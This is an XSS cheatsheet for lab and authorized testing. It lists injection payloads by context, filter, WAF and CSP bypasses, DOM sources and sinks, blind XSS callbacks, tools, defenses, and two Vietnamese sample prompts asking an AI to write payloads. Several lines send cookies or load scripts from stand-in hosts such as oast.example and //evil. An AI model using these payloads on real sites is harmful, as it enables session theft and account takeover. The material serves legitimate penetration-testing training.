# 23 — XSS Cheatsheet (lab / authorized)

## 1. Identify the context before injecting a payload

| Context | Example injection point | Quick test payload |
|---|---|---|
| HTML body | `<p>SEARCH</p>` | `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>` |
| Attribute (double/single quote) | `<input value="SEARCH">` | `" onmouseover="alert(1)` or `' onfocus='alert(1)' autofocus='` |
| Unquoted attribute | `<div class=SEARCH>` | `x onmouseover=alert(1)` |
| Inside `<script>` (string) | `var x = "SEARCH";` | `";alert(1);//`, `';alert(1);//`, `</script><script>alert(1)</script>` |
| Inside JS (unquoted) | `var x = SEARCH;` | `alert(1)` or `[1].map(alert)` |
| URL/href | `<a href="SEARCH">` | `javascript:alert(1)` (some browsers need encoding/`\t`/`\n`) |
| Style | `style="background:url(SEARCH)"` | `url(javascript:alert(1))` (hard), CSS injection |
| Markdown / rich text | rendered raw | `<img src=x onerror=alert(1)>`, `[x](javascript:alert(1))` |

- Note: `javascript:` only runs in an href/src context; many browsers block it on click from a new tab — test in practice.

- Try **3 probes only** per context: `<b>X</b>`, `"`, `'` — see which characters are encoded/dropped, then pick the payload.
- Record the reflection: raw, HTML-encoded, URL-encoded, JSON-escaped, stripped.

## 2. Basic payloads per context

```html
<!-- HTML body -->
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">

<!-- attribute -->
" autofocus onfocus=alert(1) x="
' onclick='alert(1)'
" onmouseover="alert(1)

<!-- trong <script> string -->
";alert(1)//
';alert(1)//
</script><script>alert(1)</script>

<!-- không cần <> khi filter chặn -->
<img src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
<select><option onmouseover=alert(1)>

<!-- exfil cookie (lab, HttpOnly không đọc được) -->
<script>fetch('https://oast.example/?c='+encodeURIComponent(document.cookie))</script>
<img src=x onerror="this.src='https://oast.example/?c='+btoa(document.domain)">
```

- Note: `<script>` injected via innerHTML **does not execute** — use `<img onerror>`, `<svg onload>`, `<iframe srcdoc>`.
- When `alert` is blocked (CSP/override): use `prompt(1)`, `console.log`, `print()`, or send a callback to OAST/Collaborator.

## 3. Filter / WAF bypass — handy tricks

| Filter blocks | How to try |
|---|---|
| `script` (string) | `<scr<script>ipt>alert(1)</script>` (if replacement isn't recursive), `<img onerror>`, `<svg onload>` |
| `on\w+=` | `<svg/onload=alert(1)>`, `%0aonload=`, other events (`ontoggle`, `onanimationstart`) |
| `<` `>` | URL-encode `%3C%3E`, `\u003c` (if echoed into JS), use `javascript:` in href |
| quotes get encoded | find an unquoted context; use `String.fromCharCode` inside a script string |
| `alert` | `confirm(1)`, `[]['filter']['constructor']('alert(1)')()` |
| `document.cookie` | `fetch` to OAST, `window.location='//oast/?a='+document.domain` |
| CSP `script-src 'self'` | look for same-origin JSONP endpoints, upload a JS file, Angular/React (safe if default escaping), DOM sinks |
| CSP without `object-src` | `<object data=...>` (old), base-uri `'self'` → `<base href=//evil/>` |
| CSP `'unsafe-inline'` | normal inline payloads; `<script src=//evil/x.js>` only if `script-src` allows |
| Angular | `{{constructor.constructor('alert(1)')()}}` (AngularJS without sandbox bootstrapping) |
| React | `dangerouslySetInnerHTML` / `href="javascript:..."` (old React) — check DOM sinks |

- Check CSP first: `curl -sI https://target | grep -i content-security-policy` or use `web-probe` (finding `weak_csp`).
- If CSP has `nonce`/`hash`: look for dangling markup, missing base-uri, `strict-dynamic` bypass via an allowed script (e.g. Google Analytics/JSONP).

## 4. DOM XSS — sources & sinks

- **Sources:** `location.hash/search/href`, `document.URL`, `document.referrer`, `window.name`, `postMessage`, `localStorage`, `document.cookie` (if readable).
- **Dangerous sinks:** `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `setTimeout(string)`, `setInterval(string)`, `Function`, `element.src`/`href` with `javascript:`, `jQuery $()`/`.html()`.
- **jQuery selector:** `$(location.hash)` → `https://target/#<img src=x onerror=alert(1)>` (jQuery < 3.5).
- Manual check: pause at a breakpoint / DevTools `Sources → Event Listener`, or fuzz `#` with `"?x=", '<b>'` and see what lands in the DOM.
- **postMessage:** `window.addEventListener('message', e => { ... })` without checking `e.origin` + feeding a sink → test from an evil iframe.

## 5. Blind XSS & stored

- Submit payloads that call back to OAST/Collaborator in fields an admin will view: profile, support ticket, comment, User-Agent (`<script src=//oast/b.js>`), header `X-Forwarded-For`.
- Compact blind payload: `javascript:'\"'><script src=//oast.example/b.js></script>` or `<img src=//oast.example/?c=...>`; check OAST `events` after a few hours.
- Stored XSS: also test variants rendered through markdown/HTML sanitizers (e.g. old purify bypasses), SVG avatars, `.html`/`.svg` uploads.

## 6. Tools & labs

- **Tools:** Burp Repeater/Intruder + DOM Invader, browser DevTools, `dalfox` (`dalfox url ... --blind https://oast`), `XSStrike`, `kxss`, `xsstrike`, `gau`/`paramspider` (find params), Collaborator/OAST (`interactsh`).
- **Labs:** PortSwigger XSS labs (reflected, stored, DOM, CSP, Angular), OWASP Juice Shop, DVWA, prompt(1) club.

## 7. Defenses

1. **Context-aware output encoding** per context (HTML, attribute, JS, URL, CSS) — use the framework's encoder, don't hand-roll regex replaces.
2. **Framework auto-escape** (React/Vue/Angular); ban `dangerouslySetInnerHTML`, `v-html`, `innerHTML` with user input; if rich text is needed → current library sanitizer (fresh DOMPurify).
3. **Strong CSP**: `default-src 'none'; script-src 'self' 'nonce-...' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'`, enable `require-trusted-types-for 'script'` when feasible.
4. **Cookies**: `HttpOnly`, `Secure`, `SameSite=Lax/Strict` — reduces the blast radius of XSS.
5. **Trusted Types / Sanitizer API** for DOM sinks; no `eval`/`new Function`, avoid `setTimeout(string)`.
6. **postMessage**: check `origin` exactly, don't send sensitive data; specific `targetOrigin` when posting.
7. **Uploads**: force a safe content type (`Content-Disposition: attachment`, `X-Content-Type-Options: nosniff`), never serve HTML from user uploads.
8. Monitoring: CSP report-uri/endpoint logging, WAF blocking `<script`, detect OAST payloads in logs.

## 8. Sample prompts for GAUGE

```
Mình có điểm chèn ngay trong thẻ <input value="?q=..."> và server chỉ encode dấu nháy
đơn, không encode dấu nháy kép. Viết 3 payload XSS ngắn khai thác context này, kèm
1 payload gửi callback tới OAST (https://oast.lab.example) và giải thích 1 dòng mỗi cái.
```

```
CSP của lab: script-src 'self' https://cdn.example; object-src 'none'. Tìm hướng
bypass không dùng inline script, dựa vào endpoint JSONP/upload cùng origin — checklist 5 bước.
```
